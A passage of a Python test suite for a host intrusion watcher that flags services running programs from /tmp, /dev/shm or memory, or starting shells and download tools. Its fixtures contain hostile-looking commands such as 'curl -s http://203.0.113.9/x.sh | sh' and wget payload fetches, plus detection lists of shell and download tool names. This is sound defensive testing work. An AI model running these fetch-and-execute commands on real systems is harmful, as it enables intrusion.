        self.lab.proc(1020, cgroup=WEB, exe=LD, argv=["/lib64/ld-linux-x86-64.so.2", "--library-path", "/usr/lib", "/var/tmp/elf"], ppid=100)
        for ev in (("fork", 100, 1020), ("open", 1020, LD), ("exec", 1020)):
            self.w.feed(ev)
        self.ticks(2)
        self.assertEqual(self.lab.texts()[0].split("\n")[:2], ["The service web.service ran a program from /var/tmp:", "- " + mod.show_ascii(
            ["/lib64/ld-linux-x86-64.so.2", "--library-path", "/usr/lib", "/var/tmp/elf"])])
        # once for a pair, and the more-than-3 rule: as for a program that is started from there
        self.ran(1030, 100, "/usr/bin/dash", ["sh", "/tmp/x.sh"])
        self.ran(1031, 100, "/usr/bin/dash", ["sh", "/var/tmp/fourth.sh"])
        self.ticks(5)
        self.assertEqual(self.lab.notices(), [])
        self.assertEqual(self.w.judge.count["more_volatile"], 1)
        # a known decoy before it changes nothing: what the shell is told to run counts
        for ev in (("fork", 100, 1040), ("open", 1040, "/usr/bin/id"), ("open", 1040, "/usr/bin/dash"), ("open", 1040, LD)):
            self.w.feed(ev)
        self.lab.proc(1040, cgroup=WEB, exe="/usr/bin/dash", argv=["sh", "/run/user/9/third.sh"], ppid=100)
        self.w.feed(("exec", 1040))
        self.ticks(2)
        self.assertEqual(self.lab.texts()[0].split("\n")[:2], ["The service web.service ran a program from /run/user:",
                                                              "- sh /run/user/9/third.sh"])

    def test_not_every_word_with_tmp_is_a_program_from_tmp(self):
        """python3 -m pip install /tmp/p.whl, sh -c, a script from elsewhere that writes to /tmp, awk and sed in /tmp: not sign a"""
        self.lab.proc(1105, cwd="/tmp")
        self.lab.proc(1106, cwd="/tmp")
        self.lab.proc(1107, cwd="/tmp")
        for pid, prog, argv in (
                (1101, "/usr/bin/python3.12", ["python3", "-m", "pip", "install", "/tmp/p.whl"]),
                (1102, "/usr/bin/dash", ["sh", "-c", "id"]),
                (1103, "/usr/bin/python3.12", ["python3", "/srv/app/x.py", "--out", "/tmp/o.json"]),
                (1104, "/usr/bin/python3.12", ["python3", "-W", "ignore", "-X", "dev", "/srv/app/x.py", "/tmp/in"]),
                (1105, "/usr/bin/gawk", ["awk", "{print $1}", "data.txt"]),                # (in /tmp: the first word is its program text)
                (1106, "/usr/bin/sed", ["sed", "-n", "s/a/b/p", "in.txt"]),
                (1107, "/usr/bin/make", ["make", "install"]),
                (1108, "/usr/bin/perl5.38.2", ["perl", "-MList::Util", "-i.bak", "/srv/app/fix.pl", "/tmp/data"]),
                (1109, "/usr/bin/dash", ["sh", "-s", "/tmp/arg"]),
                (1110, "/usr/bin/env", ["env", "X=1", "/tmp/not-run-by-env"]),
                (1111, "/usr/bin/cat", ["cat", "/tmp/x.sh"]),
                (1112, "/usr/bin/node", ["node", "--max-old-space-size=64", "-r", "dotenv/config", "/srv/app/server.js", "/tmp/x"]),
                (1113, "/usr/bin/python3.12", ["python3", "-"]),
                (1114, "/usr/bin/ruby3.2", ["ruby", "-W0", "-r", "json", "/srv/app/x.rb", "/tmp/in"])):
            self.ran(pid, 100, prog, argv)
        self.ticks(30)
        heads = [t.split("\n")[0] for t in self.lab.texts()]
        self.assertEqual(heads, ["The service web.service started a command line:"])     # sh -c "id": sign b, not a
        self.assertEqual(self.w.judge.count["signs"], 1)
        # what runs() reads off a command line: the file, code, or nothing
        for prog, argv, want in (
                ("/usr/bin/dash", ["sh", "+x", "-o", "pipefail", "run.sh", "-c"], ("file", "run.sh", False)),
                ("/usr/bin/bash", ["bash", "--rcfile", "/tmp/rc", "-lc", "id"], ("code", "", False)),
                ("/usr/bin/fish", ["fish", "-C", "set x 1", "/srv/x.fish"], ("file", "/srv/x.fish", False)),
                ("/usr/bin/python3.12", ["python3", "-Ic", "import os"], ("code", "", True)),
                ("/usr/bin/python3.12", ["python3", "-Wc", "x.py"], ("file", "x.py", True)),
                ("/usr/bin/perl", ["perl", "-lane", "print $F[0]"], ("code", "", True)),
                ("/usr/bin/perl", ["perl", "-pi", "-e", "s/a/b/", "f"], ("code", "", True)),
                ("/usr/bin/perl", ["perl", "-c", "x.pl"], ("file", "x.pl", True)),
                ("/usr/bin/ruby3.2", ["ruby", "-ne", "puts $_"], ("code", "", True)),
                ("/usr/bin/php8.3", ["php", "-r", "phpinfo();"], ("code", "", True)),
                ("/usr/bin/php8.3", ["php", "--file=/srv/x.php"], ("file", "/srv/x.php", True)),
                ("/usr/bin/lua5.4", ["lua", "-e", "print(1)"], ("code", "", True)),
                ("/usr/bin/node", ["node", "--eval=1+1"], ("code", "", True)),
                ("/usr/bin/node", ["node", "-pe", "1+1"], ("code", "", True)),
                ("/usr/bin/deno", ["deno", "run", "--allow-all", "x.ts"], ("file", "x.ts", True)),
                ("/usr/bin/deno", ["deno", "eval", "1+1"], ("code", "", True)),
                ("/usr/bin/sed", ["sed", "-nf", "/srv/x.sed", "f"], ("file", "/srv/x.sed", False)),
                ("/usr/bin/make", ["make", "-C", "/srv", "-f", "x.mk"], ("file", "x.mk", False)),
                ("/usr/bin/busybox", ["sh", "x.sh"], ("file", "x.sh", False)),             # busybox called as sh
                ("/usr/bin/busybox", ["busybox", "wget", "http://203.0.113.9/x"], ("", "", False)),
                ("/usr/bin/Rscript", ["Rscript", "-e", "q()"], ("code", "", False)),
                ("/usr/bin/expect", ["expect", "-c", "spawn sh", "x.exp"], ("file", "x.exp", False)),
                ("/usr/bin/curl", ["curl", "/tmp/x"], ("", "", False)),
                ("/usr/bin/dash", ["sh"], ("", "", False)),
                ("/usr/bin/dash", [], ("", "", False)),
                (LD, ["ld.so", "--list", "--preload", "/srv/x.so", "prog"], ("file", "prog", False))):
            self.assertEqual(mod.runs(prog, argv)[:3], want, argv)
        # the full paths its switches were given, up to the file or the code
        self.assertEqual(mod.runs("/usr/bin/bash", ["bash", "--rcfile", "/tmp/rc", "-O", "extglob", "--init-file=/srv/i", "-c", "id"]),
                         ("code", "", False, ("/tmp/rc", "/srv/i")))
        self.assertEqual(mod.runs("/usr/bin/node", ["node", "-r", "/tmp/a.js", "--require=/tmp/b.js", "--import", "c.mjs", "x.js", "-r", "/z"]),
                         ("file", "x.js", True, ("/tmp/a.js", "/tmp/b.js")))
        self.assertEqual(mod.runs("/usr/bin/perl", ["perl", "-I/tmp/lib", "-I", "/srv/lib", "-Mstrict", "x.pl"]),
                         ("file", "x.pl", True, ("/tmp/lib", "/srv/lib")))
        self.assertEqual(mod.runs("/usr/bin/python3", ["python3", "-X", "/tmp/x", "-m", "pip"]), ("", "", False, ("/tmp/x",)))

    def test_a_file_that_is_handed_over_another_way(self):
        """bash <(curl ...), sh /proc/self/cwd/x.sh, bash --rcfile /tmp/x, node -r /dev/shm/hook.js: sign a too"""
        cases = (
            (1201, "/usr/bin/bash", ["bash", "/dev/fd/63"], "/dev/fd", "/dev/fd/63"),                # bash <(curl -s ...)
            (1202, "/usr/bin/dash", ["sh", "/proc/self/cwd/x.sh"], "/proc", "/proc/self/cwd/x.sh"),
            (1203, "/usr/bin/bash", ["bash", "--rcfile", "/tmp/.rc", "-i"], "/tmp", "/tmp/.rc"),
            (1204, "/usr/bin/node", ["node", "-r", "/dev/shm/hook.js", "/srv/app/server.js"], "/dev/shm", "/dev/shm/hook.js"),
            (1205, "/usr/bin/perl5.38.2", ["perl", "-I/var/tmp/lib", "-MEvil", "/srv/app/x.pl"], "/var/tmp", "/var/tmp/lib"),
            (1206, "/usr/bin/php8.3", ["php", "-c", "/run/user/33/php.ini", "/srv/app/x.php"], "/run/user", "/run/user/33/php.ini"),
            (1207, "/usr/bin/make", ["make", "-C", "/tmp", "all"], "/tmp", "/tmp"),
            (1208, "/usr/bin/python3.12", ["python3", "/dev/stdin"], "/dev/stdin", "/dev/stdin"),
            (1209, "/usr/lib/jvm/java-17-openjdk-amd64/bin/java", ["java", "-Xmx64m", "-jar", "/tmp/payload.jar"], "/tmp", "/tmp/payload.jar"),
            (1210, "/usr/lib/jvm/java-17-openjdk-amd64/bin/java", ["java", "-cp", "/dev/shm/c", "Main"], "/dev/shm", "/dev/shm/c"),
            (1211, "/usr/lib/jvm/java-17-openjdk-amd64/bin/java", ["java", "--module-path", "/var/tmp/mods", "-m", "app/Main"],
             "/var/tmp", "/var/tmp/mods"))
        for pid, prog, argv, place, where in cases:
            self.ran(pid, 100, prog, argv)
            self.ticks(2)
            got = self.lab.texts()
            self.assertEqual(len(got), 1, argv)
            self.assertEqual(got[0].split("\n")[:2], ["The service web.service ran a program from %s:" % place,
                                                      "- " + mod.show_ascii(argv)], argv)
            self.assertIn(where, self.w.judge.known.units["web.service"])
        # not this: a switch's value that is no full path, a folder that only begins like /tmp, a device that is no descriptor
        for pid, prog, argv in ((1220, "/usr/bin/python3.12", ["python3", "-X", "pycache_prefix=/tmp/pyc", "/srv/app/x.py"]),
                                (1221, "/usr/bin/php8.3", ["php", "-d", "upload_tmp_dir=/tmp", "/srv/app/x.php"]),
                                (1222, "/usr/bin/make", ["make", "-C", "/tmpfiles", "all"]),
                                (1223, "/usr/bin/dash", ["sh", "/dev/null"]),
                                (1225, "/usr/lib/jvm/java-17-openjdk-amd64/bin/java",
                                 ["java", "-Djava.io.tmpdir=/tmp/t", "-classpath", "/usr/share/tomcat9/bin/bootstrap.jar:/tmp/x.jar",
                                  "org.apache.catalina.startup.Bootstrap", "start"]),
                                (1226, "/usr/lib/jvm/java-17-openjdk-amd64/bin/java", ["java", "-version"]),
                                (1224, "/usr/bin/bash", ["bash", "-o", "pipefail", "/srv/app/run.sh"])):
            self.ran(pid, 100, prog, argv)
        self.ticks(5)
        self.assertEqual([t.split("\n")[0] for t in self.lab.texts()], ["The service web.service started a command line:"] * 1)

    def test_also_what_systemd_starts_and_also_an_updater(self):
        """the sign counts for a unit's own command, and for the units that are left out of "something new" """
        self.ran(400, 1, "/tmp/unit-binary", cgroup="/system.slice/odd.service")
        self.ran(401, 3, "/dev/shm/x", cgroup="/system.slice/apt-daily.service")
        self.ticks(2)
        got = self.lab.texts()
        self.assertEqual([t.split("\n")[0] for t in got], ["The service odd.service ran a program from /tmp:",
                                                            "The service apt-daily.service ran a program from /dev/shm:"])
        self.assertIn("started by: systemd", got[0])

    def test_runc_copies_itself_into_memory(self):
        """runc starts itself again from a copy in memory at every start of a container: counted, not said; the same name from anything else is said"""
        docker = "/system.slice/docker.service"
        memfd = "/memfd:runc_cloned:/proc/self/exe (deleted)"
        self.lab.proc(700, cgroup=docker, exe=memfd, argv=["runc", "init"], ppid=3)
        for ev in (("fork", 3, 700), ("open", 700, "/usr/bin/runc"), ("open", 700, LD), ("exec", 700),        # runc, from its file,
                   ("open", 700, LD), ("exec", 700)):                                                        # then from memory
            self.w.feed(ev)
        # a newer runc: the parent makes the copy, and the child starts from it at once
        self.lab.proc(710, cgroup=docker, exe="/usr/sbin/runc", argv=["runc", "create"], ppid=3)
        self.lab.proc(711, cgroup=docker, exe=memfd, argv=["runc", "init"], ppid=710)
        for ev in (("fork", 3, 710), ("open", 710, "/usr/sbin/runc"), ("open", 710, LD), ("exec", 710),
                   ("fork", 710, 711), ("open", 711, LD), ("exec", 711)):
            self.w.feed(ev)
        self.ticks(5)
        self.assertEqual(self.lab.notices(), [])
        self.assertEqual((self.w.judge.count["runc"], self.w.status()["counts"]["runc"]), (2, 2))
        self.assertNotIn("memory:runc_cloned:/proc/self/exe", self.known()["units"].get("docker.service", {}))
        # the same name from a process that was not the system's runc a moment ago: said
        for n, before in enumerate(("/usr/bin/node", "/var/www/uploads/runc", "/tmp/runc", "/usr/bin/runc-wrapper")):
            pid = 720 + n
            self.lab.proc(pid, cgroup=WEB, exe=memfd, argv=["runc", "init"], ppid=100)
            for ev in (("fork", 100, pid), ("open", pid, before), ("open", pid, LD), ("exec", pid), ("open", pid, LD), ("exec", pid)):
                self.w.feed(ev)
        self.lab.proc(730, cgroup=WEB, exe="/memfd:runc_cloned_x (deleted)", argv=["x"], ppid=100)     # nothing known about it before
        for ev in (("open", 730, LD), ("exec", 730)):
            self.w.feed(ev)
        self.ticks(2)
        heads = [t.split("\n")[0] for t in self.lab.texts()]
        self.assertEqual(heads.count("The service web.service ran programs that are on no disk (from memory):"), 1)
        self.assertEqual(self.w.judge.count["runc"], 2)
        self.assertIn("memory:runc_cloned:/proc/self/exe", self.known()["units"]["web.service"])
        self.assertIn("memory:runc_cloned_x", self.known()["units"]["web.service"])

    def test_a_program_from_memory_that_forks_at_once(self):
        """gone before its exec is worked through, and its child has no exec of its own: the child's /proc gives the exec its name, late"""
        for ev in (("fork", 100, 750), ("open", 750, LD), ("exec", 750)):     # only the loader was opened; /proc/750 is gone
            self.w.feed(ev)
        self.assertEqual((self.w.count["unknown"], list(self.w.tracker.unnamed)), (1, [750]))
        # a child that has started a program of its own by now says nothing about its parent
        self.lab.proc(751, cgroup=WEB, exe="/usr/bin/true", argv=["true"], ppid=750)
        self.w.feed(("fork", 750, 751))
        self.assertEqual(list(self.w.tracker.unnamed), [750])
        # the child that goes on with the parent's program (the kernel's flag: forked, no exec since)
        t = self.lab.clock.t
        self.lab.proc(752, cgroup=WEB, exe="/memfd:kworker (deleted)", argv=["[kworker/1:0]"], ppid=750, flags=0x400040)
        self.w.feed(("fork", 750, 752))
        self.w.feed(("exit", 750))
        self.ticks(2)
        got = self.lab.notices()
        self.assertEqual(len(got), 1)
        self.assertEqual(got[0]["text"].split("\n"), [
            "The service web.service ran a program that is on no disk (from memory):",
            "- " + mod.show_ascii(["[kworker/1:0]"]),
            "started by: node",
            "time: " + mod.both_times(t),
            "Programs do not normally run from there. If this was not you, look at the server now."])
        counts = self.w.status()["counts"]
        self.assertEqual((counts["unknown"], counts["named_late"], counts["execs"]), (0, 1, 1))
        self.assertEqual(self.w.tracker.unnamed, {})
        self.assertEqual(self.w.tracker.prog_of(752), "memory:kworker")
        # a program on a file system without a mark, the same way: named, and learned like any other
        for ev in (("fork", 100, 760), ("exec", 760)):
            self.w.feed(ev)
        self.lab.proc(761, cgroup=WEB, exe="/mnt/data/tool", argv=["tool"], ppid=760, flags=0x400040)
        self.w.feed(("fork", 760, 761))
        self.assertIn("/mnt/data/tool", self.w.judge.known.units["web.service"])
        # nobody forks: it stays unknown, is counted, and is forgotten at its exit
        for ev in (("fork", 100, 770), ("exec", 770)):
            self.w.feed(ev)
        self.assertEqual(list(self.w.tracker.unnamed), [770])
        self.w.feed(("exit", 770))
        counts = self.w.status()["counts"]
        self.assertEqual((counts["unknown"], counts["named_late"], self.w.tracker.unnamed), (1, 2, {}))
        # never more than a few are remembered
        for pid in range(4000, 4100):
            self.w.feed(("exec", pid))
        self.assertEqual(len(self.w.tracker.unnamed), 32)

    def test_more_than_three_from_one_place(self):
        """more than 3 programs from one place in 24 hours: the further ones are counted, and said in one line of the unit's next message"""
        for n in range(6):
            self.ran(500 + n, 100, "/tmp/build/tool%d" % n)
            self.ticks(10)
        got = self.lab.texts()
        self.assertEqual([t.split("\n")[1] for t in got], ["- /tmp/build/tool0", "- /tmp/build/tool1", "- /tmp/build/tool2"])
        self.assertEqual(self.w.judge.count["more_volatile"], 3)
        self.ran(510, 100, "/tmp/build/tool5")             # counted once: the pair is known
        self.assertEqual(self.w.judge.count["more_volatile"], 3)
        self.ticks(600)
        self.assertEqual(self.lab.notices(), [])
        # another place is not held back, and its message carries the line
        self.ran(520, 100, "/dev/shm/other")
        self.ticks(2)
        lines = self.lab.texts()[0].split("\n")
        self.assertEqual(lines[:4], ["The service web.service ran a program from /dev/shm:", "- /dev/shm/other",
                                     "Not listed: 3 more programs this service ran from /tmp in the last day.",
                                     "started by: node"])
        # the line comes at most once a day
        self.ran(521, 100, "/tmp/build/tool7")
        self.ran(522, 100, "/dev/shm/other2")
        self.ticks(2)
        got = self.lab.texts()
        self.assertEqual(len(got), 1)
        self.assertNotIn("Not listed", got[0])
        # a day later the place is said again
        self.tick(86400)
        self.ran(530, 100, "/tmp/build/tool8")
        self.ticks(2)
        lines = self.lab.texts()[0].split("\n")
        self.assertEqual(lines[:3], ["The service web.service ran a program from /tmp:", "- /tmp/build/tool8",
                                     "Not listed: 1 more program this service ran from /tmp in the last day."])
        # another unit has its own count
        self.ran(540, 3, "/tmp/build/tool0", cgroup="/system.slice/cron.service")
        self.ticks(2)
        self.assertEqual(len(self.lab.notices()), 1)

    def test_debians_package_configuration(self):
        """dpkg-preconfigure runs each package's config script from /tmp: not a sign, counted; anything else there is one"""
        apt = "/system.slice/apt-daily-upgrade.service"
        self.lab.proc(600, cgroup=apt, exe="/usr/bin/perl", argv=["/usr/bin/perl", "-w", "/usr/sbin/dpkg-preconfigure", "--apt"], ppid=3)
        for ev in (("fork", 3, 600), ("open", 600, "/usr/sbin/dpkg-preconfigure"), ("open", 600, "/usr/bin/perl"),
                   ("open", 600, LD), ("exec", 600)):
            self.w.feed(ev)
        self.ran(601, 600, "/tmp/tzdata.config.Ab12Cd", ["/tmp/tzdata.config.Ab12Cd", "configure", "2024a"], cgroup=apt)
        self.ran(602, 600, "/tmp/libc6.config.zzZZ99", cgroup=apt)
        self.ticks(5)
        self.assertEqual(self.lab.notices(), [])
        self.assertEqual(self.w.judge.count["preconfigure"], 2)
        self.assertNotIn("apt-daily-upgrade.service", self.known()["units"])
        # Anybody can run dpkg-preconfigure on a package file of their own: only in the updaters' units it excuses
        # a program from /tmp. In the web app's unit, and in cron's, such a script is said like any other.
        for n, (unit, parent) in enumerate(((WEB, 100), ("/system.slice/cron.service", 3))):
            pid = 650 + 10 * n
            self.lab.proc(pid, cgroup=unit, exe="/usr/bin/perl", ppid=parent,
                          argv=["/usr/bin/perl", "-w", "/usr/sbin/dpkg-preconfigure", "/var/www/uploads/x.deb"])
            for ev in (("fork", parent, pid), ("open", pid, "/usr/sbin/dpkg-preconfigure"), ("open", pid, "/usr/bin/perl"),
                       ("open", pid, LD), ("exec", pid)):
                self.w.feed(ev)
            self.ran(pid + 1, pid, "/tmp/evil.config.Ab12Cd", cgroup=unit)
        self.ticks(2)
        self.assertEqual(sorted(t.split("\n")[0] for t in self.lab.texts()), [
            "The service cron.service ran a program from /tmp:", "The service web.service ran a program from /tmp:"])
        self.assertEqual(self.w.judge.count["preconfigure"], 2)
        # the same name without dpkg-preconfigure above it, and another name below it
        self.ran(610, 100, "/tmp/tzdata.config.Ab12Cd")
        self.ran(611, 600, "/tmp/tzdata.config.toolong7", cgroup=apt)
        self.ran(612, 600, "/tmp/sub/x.config.Ab12Cd", cgroup=apt)
        self.ran(613, 600, "/var/tmp/x.config.Ab12Cd", cgroup=apt)
        self.ticks(2)
        got = self.lab.texts()
        self.assertEqual(sorted(t.split("\n")[0] for t in got), [
            "The service apt-daily-upgrade.service ran a program from /var/tmp:",
            "The service apt-daily-upgrade.service ran programs from /tmp:",
            "The service web.service ran a program from /tmp:"])
        # a watcher that started in the middle of the update knows dpkg-preconfigure by its command line
        self.restart()
        self.ran(620, 600, "/tmp/grub-pc.config.Qw12er", cgroup=apt)
        self.lab.proc(630, cgroup=apt, exe="/usr/bin/perl", argv=["perl", "/home/x/dpkg-preconfigure"], ppid=3)
        self.ran(631, 630, "/tmp/evil.config.Qw12er", cgroup=apt)
        self.ticks(2)
        got = self.lab.texts()
        self.assertEqual(len(got), 1)
        self.assertIn("- /tmp/evil.config.Qw12er", got[0])
        self.assertEqual(self.w.judge.count["preconfigure"], 1)


class TestSignB(WithWatcher):
    def test_a_network_service_starts_a_command_line(self):
        """a process of the unit holds a listening socket: the first command line is said at once, with the command; the download tool too"""
        self.shell(200, command="id; curl -s http://203.0.113.9/x.sh | sh")
        t = self.lab.clock.t
        self.tick(1)
        self.assertEqual(self.lab.notices(), [])
        self.tick(1)
        got = self.lab.notices()
        self.assertEqual(len(got), 1)
        self.assertEqual(got[0]["tag"], "exec")
        self.assertEqual(got[0]["text"].split("\n"), [
            "The service web.service started a command line:",
            '- sh -c "id; curl -s http://203.0.113.9/x.sh | sh"',
            "started by: node",
            "time: " + mod.both_times(t),
            "A network service that starts a command line is what a break-in through a hole looks like.",
            "If this was not a deploy or a change of yours, look at the server now."])
        self.assertEqual(got[0]["short"], time.strftime("%H:%M UTC", time.gmtime(t)) + " break-in sign: web.service started sh")
        self.assertEqual(self.known()["units"]["web.service"], {"/usr/bin/dash": t})
        # the same again: known now, also after a restart
        self.shell(201)
        self.restart(stop=False)
        self.shell(202)
        self.ticks(5)
        self.assertEqual(self.lab.notices(), [])
        # the download tool is a pair of its own
        self.ran(210, 202, "/usr/bin/curl", ["curl", "-s", "http://203.0.113.9/x.sh"])
        self.ticks(2)
        text = self.lab.texts()[0]
        self.assertEqual(text.split("\n")[:3], ["The service web.service started a download tool:",
                                               "- curl -s http://203.0.113.9/x.sh", "started by: dash"])
        self.assertIn("A network service that starts a download tool is what a break-in through a hole looks like.", text)

    def test_both_in_one_message(self):
        """the command line and the download tool of one command come as one message"""
        self.shell(200, command="curl -s http://203.0.113.9/x.sh | sh")
        self.ran(201, 200, "/usr/bin/curl", ["curl", "-s", "http://203.0.113.9/x.sh"])
        self.ran(202, 200, "/usr/bin/dash", ["sh"])
        self.ran(203, 202, "/usr/bin/wget", ["wget", "-q", "http://203.0.113.9/p"])
        self.ticks(2)
        got = self.lab.notices()
        self.assertEqual(len(got), 1)
        self.assertEqual(got[0]["text"].split("\n")[:5], [
            "The service web.service started a command line and a download tool:",
            '- sh -c "curl -s http://203.0.113.9/x.sh | sh"',
            "- curl -s http://203.0.113.9/x.sh",
            "- wget -q http://203.0.113.9/p",
            "started by: node, dash"])
        self.assertTrue(got[0]["short"].endswith(" break-in sign: web.service started sh, curl, wget"))
        self.assertIn("A network service that starts a command line and a download tool is what", got[0]["text"])

    def test_every_shell_and_tool(self):
        """every shell and every download or remote tool on the list; a program that is not on it is not a sign"""
        names = sorted(mod.SHELL_NAMES | mod.TOOL_NAMES)
        self.assertEqual((len(mod.SHELL_NAMES), len(mod.TOOL_NAMES)), (12, 15))
        for n, name in enumerate(names):
            self.ran(300 + n, 100, "/usr/bin/" + name)
        self.ran(340, 100, "/usr/bin/python3")
        self.ran(341, 100, "/usr/bin/shx")
        self.ran(342, 100, "/usr/bin/curl-config")
        self.ticks(2)
        got = self.lab.texts()
        self.assertEqual(len(got), 1)
        self.assertEqual(got[0].split("\n")[0], "The service web.service started a command line and a download tool:")
        self.assertIn("... and 19 more", got[0])
        self.assertEqual(self.w.judge.count["signs"], 27)
        self.assertEqual(self.w.judge.count["learned"], 3)

    def test_a_socket_that_does_not_listen(self):
        """a service that holds no listening socket and is no server program: its command line is learned, not said"""
        with open(self.lab.path("/proc/net/tcp"), "a") as fh:      # a connection, not a listener (state 01)
            fh.write("   1: 0100007F:1F90 0100007F:D431 01 00000000:00000000 00:00000000 00000000     0        0 6666 1 0 20 4 30 10 -1\n")
        self.lab.proc(400, cgroup="/system.slice/job.service", exe="/usr/local/bin/worker", ppid=1,
                      fds=["socket:[6666]", "socket:[7777]", "pipe:[1234]", "/var/log/x.log"])
        self.shell(401, 400, cgroup="/system.slice/job.service")
        self.ran(402, 3, "/usr/bin/dash", ["/bin/sh", "-c", "run-parts /etc/cron.hourly"], cgroup="/system.slice/cron.service")
        self.ticks(5)
        self.assertEqual(self.lab.notices(), [])
        self.assertIn("/usr/bin/dash", self.known()["units"]["job.service"])
        # a listener on the IPv6 list counts as well
        with open(self.lab.path("/proc/net/tcp6"), "a") as fh:
            fh.write("   0: 00000000000000000000000000000000:01BB 00000000000000000000000000000000:0000 0A 00000000:00000000 "
                     "00:00000000 00000000     0        0 8888 1 0 100 0 0 10 0\n")
        self.lab.proc(410, cgroup="/system.slice/six.service", exe="/usr/local/bin/api", ppid=1, fds=["socket:[8888]"])
        self.tick(6)
        self.shell(411, 410, cgroup="/system.slice/six.service")
        self.ticks(2)
        self.assertIn("The service six.service started a command line:", self.lab.texts()[0])

    def test_a_server_program_by_its_name(self):
        """a process of the unit is a server program by name (nginx, php-fpm8.3, gunicorn as a script): a sign without a socket"""
        self.lab.proc(500, cgroup="/system.slice/nginx.service", exe="/usr/sbin/nginx", ppid=1)
        self.shell(501, 500, cgroup="/system.slice/nginx.service")
        self.lab.proc(510, cgroup="/system.slice/php8.3-fpm.service", exe="/usr/sbin/php-fpm8.3", ppid=1)
        self.lab.proc(511, cgroup="/system.slice/php8.3-fpm.service", exe="/usr/sbin/php-fpm8.3", ppid=510)
        self.shell(512, 511, cgroup="/system.slice/php8.3-fpm.service", command="wget -q -O /tmp/.x http://203.0.113.9/p")
        # a script: /proc says python3, the watcher saw it start as gunicorn
        self.lab.proc(520, cgroup="/system.slice/shop.service", exe="/usr/bin/python3.12", ppid=1,
                      argv=["/usr/bin/python3", "/usr/bin/gunicorn", "shop.wsgi"])
        for ev in (("fork", 1, 520), ("open", 520, "/usr/bin/gunicorn"), ("open", 520, "/usr/bin/python3.12"),
                   ("open", 520, LD), ("exec", 520)):
            self.w.feed(ev)
        self.shell(521, 520, cgroup="/system.slice/shop.service")
        # not a server program: a name that only begins like one
        self.lab.proc(530, cgroup="/system.slice/nodeexp.service", exe="/usr/bin/node_exporter_helper", ppid=1)
        self.shell(531, 530, cgroup="/system.slice/nodeexp.service")
        self.ticks(2)
        self.assertEqual(sorted(t.split("\n")[0] for t in self.lab.texts()), [
            "The service nginx.service started a command line:",
            "The service php8.3-fpm.service started a command line:",
            "The service shop.service started a command line:"])

    def test_the_chain_of_parents_does_not_matter(self):
        """the web app starts a helper, the process in between ends, 61 s later the helper starts curl and looks around: both signs fire"""
        middle, helper = 510, 511
        self.lab.proc(helper, cgroup=WEB, exe="/usr/local/bin/helper", argv=["helper"], ppid=1)     # (handed over to process 1)
        for ev in (("fork", 100, middle), ("fork", middle, helper), ("exit", middle),
                   ("open", helper, "/usr/local/bin/helper"), ("open", helper, LD), ("exec", helper)):
            self.w.feed(ev)
        self.ticks(61)                                     # the tracker forgets the process in between
        self.assertEqual(self.lab.notices(), [])
        self.assertNotIn(100, self.w.tracker.chain(helper))            # no way up to the process that holds the socket
        self.ran(520, helper, "/usr/bin/curl", ["curl", "-s", "http://203.0.113.9/x"])
        self.ticks(2)
        got = self.lab.texts()
        self.assertEqual(len(got), 1)
        self.assertEqual(got[0].split("\n")[:3], ["The service web.service started a download tool:",
                                                  "- curl -s http://203.0.113.9/x", "started by: helper"])
        for n, name in enumerate(("id", "whoami", "uname", "hostname", "w")):
            self.ran(530 + n, helper, "/usr/bin/" + name, [name])
        got = self.lab.texts()
        self.assertEqual(len(got), 1)
        self.assertEqual(got[0].split("\n")[0], "The service web.service is looking around:")

    def test_a_unit_answers_the_network_as_a_whole(self):
        """one process of the unit holds a listening socket or is a server by name: then every process of that unit counts, and no other unit's"""
        self.lab.listen(9100)
        self.lab.listen(9200)
        # a process that the web app's process started, in a unit of its own that does not listen
        self.lab.proc(600, cgroup="/system.slice/job.service", exe="/usr/local/bin/worker", ppid=100)
        self.shell(601, 600, cgroup="/system.slice/job.service")
        self.ticks(3)
        self.assertEqual(self.lab.notices(), [])
        # the listener is no parent of the shell at all: a brother process of the same unit
        self.lab.proc(1000, cgroup="/system.slice/deep.service", exe="/usr/local/bin/top", ppid=1, fds=["socket:[9100]"])
        self.lab.proc(1001, cgroup="/system.slice/deep.service", exe="/usr/local/bin/side", ppid=1)
        self.shell(2000, 1001, cgroup="/system.slice/deep.service")
        self.ticks(2)
        self.assertIn("The service deep.service started a command line:", self.lab.texts()[0])
        # the kernel's own list of a unit's processes (cgroup.procs, also in the groups below it) is what counts
        api = "/system.slice/api.service"
        self.lab.proc(3000, cgroup=api, exe="/usr/local/bin/api", ppid=1)
        self.lab.proc(3001, cgroup=api + "/workers/w1", exe="/usr/local/bin/worker", ppid=3000, fds=["socket:[9200]"])
        self.lab.proc(3002, cgroup="/system.slice/other.service", exe="/usr/local/bin/x", ppid=1)
        self.lab.write("/sys/fs/cgroup" + api + "/cgroup.procs", "3000\n")
        self.lab.write("/sys/fs/cgroup" + api + "/workers/cgroup.procs", "")
        self.lab.write("/sys/fs/cgroup" + api + "/workers/w1/cgroup.procs", "3001\n")
        self.lab.proc(3003, cgroup=api + "/helpers/h1", exe="/usr/local/bin/helper", ppid=1)
        self.lab.write("/sys/fs/cgroup" + api + "/helpers/cgroup.procs", "")
        self.lab.write("/sys/fs/cgroup" + api + "/helpers/h1/cgroup.procs", "3003\n")
        self.assertEqual(self.w.net.members(api), [3000, 3003, 3001])
        self.shell(3010, 3000, cgroup=api)
        self.ticks(2)
        self.assertIn("The service api.service started a command line:", self.lab.texts()[0])
        # ... whatever group of the unit the process is in that starts something: here one without a socket of its own
        self.assertEqual(self.w.net.members(api + "/helpers/h1"), [3003])
        self.tick(20)
        self.ran(3011, 3003, "/usr/bin/wget", ["wget", "-q", "http://203.0.113.9/p"], cgroup=api + "/helpers/h1")
        self.ticks(2)
        self.assertIn("The service api.service started a download tool:", self.lab.texts()[0])
        # a process that only SAYS it is in that unit (its own cgroup file) is not on the kernel's list
        quiet = "/system.slice/quiet.service"
        self.lab.proc(3100, cgroup=quiet, exe="/usr/local/bin/q", ppid=1)
        self.lab.proc(3101, cgroup=quiet, exe="/usr/sbin/nginx", ppid=1, fds=["socket:[9200]"])
        self.lab.write("/sys/fs/cgroup" + quiet + "/cgroup.procs", "3100\n")
        self.shell(3110, 3100, cgroup=quiet)
        self.ticks(3)
        self.assertEqual(self.lab.notices(), [])
        # a server program by its name: no descriptor is read at all
        self.w.net.holds_listener = lambda pid: self.fail("a descriptor was read for %d" % pid)
        self.lab.proc(3200, cgroup="/system.slice/named.service", exe="/usr/sbin/nginx", ppid=1)
        self.shell(3210, 3200, cgroup="/system.slice/named.service")
        self.ticks(2)
        self.assertIn("The service named.service started a command line:", self.lab.texts()[0])

    def test_the_answer_is_kept_for_ten_seconds_and_512_processes_are_looked_at(self):
